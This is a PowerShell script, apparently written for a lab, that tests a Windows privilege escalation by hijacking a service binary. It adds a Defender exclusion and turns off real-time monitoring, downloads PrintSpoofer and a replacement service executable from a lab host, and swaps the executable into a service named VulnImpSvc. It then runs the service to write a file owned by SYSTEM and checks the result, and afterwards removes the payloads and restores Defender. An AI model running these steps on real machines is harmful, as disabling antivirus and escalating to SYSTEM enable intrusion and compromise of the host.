$ErrorActionPreference='Continue'
$exclPath = 'C:\ProgramData\VulnImpSvc'
try { Add-MpPreference -ExclusionPath $exclPath -ErrorAction Stop; Write-Output "EXCLUSION_ADDED" } catch { Write-Output ("EXCLUSION_ERR: " + $_.Exception.Message) }
try { Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue } catch {}
Start-Sleep -Seconds 1
Invoke-WebRequest -Uri 'http://files.lab.local/PrintSpoofer64.exe' -OutFile 'C:\ProgramData\VulnImpSvc\ps.exe' -UseBasicParsing -TimeoutSec 15 -ErrorAction SilentlyContinue | Out-Null
Invoke-WebRequest -Uri 'http://files.lab.local/svc_imp.exe' -OutFile 'C:\ProgramData\VulnImpSvc\svc_imp.exe' -UseBasicParsing -TimeoutSec 15 -ErrorAction SilentlyContinue | Out-Null
Write-Output ("files: ps=" + (Test-Path 'C:\ProgramData\VulnImpSvc\ps.exe') + " svc_imp=" + (Test-Path 'C:\ProgramData\VulnImpSvc\svc_imp.exe'))
$help = & 'C:\ProgramData\VulnImpSvc\ps.exe' 2>&1
Write-Output ("PS_HELP: " + (($help | Out-String).Trim()))
Copy-Item 'C:\ProgramData\VulnImpSvc\svc_imp.exe' 'C:\ProgramData\VulnImpSvc\svc.exe' -Force
Remove-Item 'C:\Users\Public\imp_system.txt','C:\Users\Public\imp_whoami.txt' -Force -ErrorAction SilentlyContinue
Start-Process -FilePath 'C:\Windows\System32\sc.exe' -ArgumentList 'start','VulnImpSvc' -WindowStyle Hidden | Out-Null
Start-Sleep -Seconds 15
Start-Process -FilePath 'C:\Windows\System32\sc.exe' -ArgumentList 'stop','VulnImpSvc' -WindowStyle Hidden | Out-Null
Start-Sleep -Seconds 2
Write-Output ("imp_system_exists=" + (Test-Path 'C:\Users\Public\imp_system.txt'))
if (Test-Path 'C:\Users\Public\imp_system.txt') {
    Write-Output ("SYSTEM_CONTENT: " + ((Get-Content 'C:\Users\Public\imp_system.txt' -TotalCount 2) -join ' | '))
    Write-Output ("SYSTEM_OWNER: " + (Get-Acl 'C:\Users\Public\imp_system.txt').Owner)
}
# Clean up payloads, restore dummy service binary
Copy-Item 'C:\Windows\System32\cmd.exe' 'C:\ProgramData\VulnImpSvc\svc.exe' -Force -ErrorAction SilentlyContinue
Remove-Item 'C:\ProgramData\VulnImpSvc\ps.exe','C:\ProgramData\VulnImpSvc\svc_imp.exe' -Force -ErrorAction SilentlyContinue
try { Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction SilentlyContinue } catch {}
try { Remove-MpPreference -ExclusionPath $exclPath -ErrorAction SilentlyContinue; Write-Output "EXCLUSION_REMOVED" } catch { Write-Output ("EXCL_REMOVE_ERR: " + $_.Exception.Message) }
Start-Sleep -Seconds 1
Write-Output ("RTP_end=" + (Get-MpComputerStatus).RealTimeProtectionEnabled)
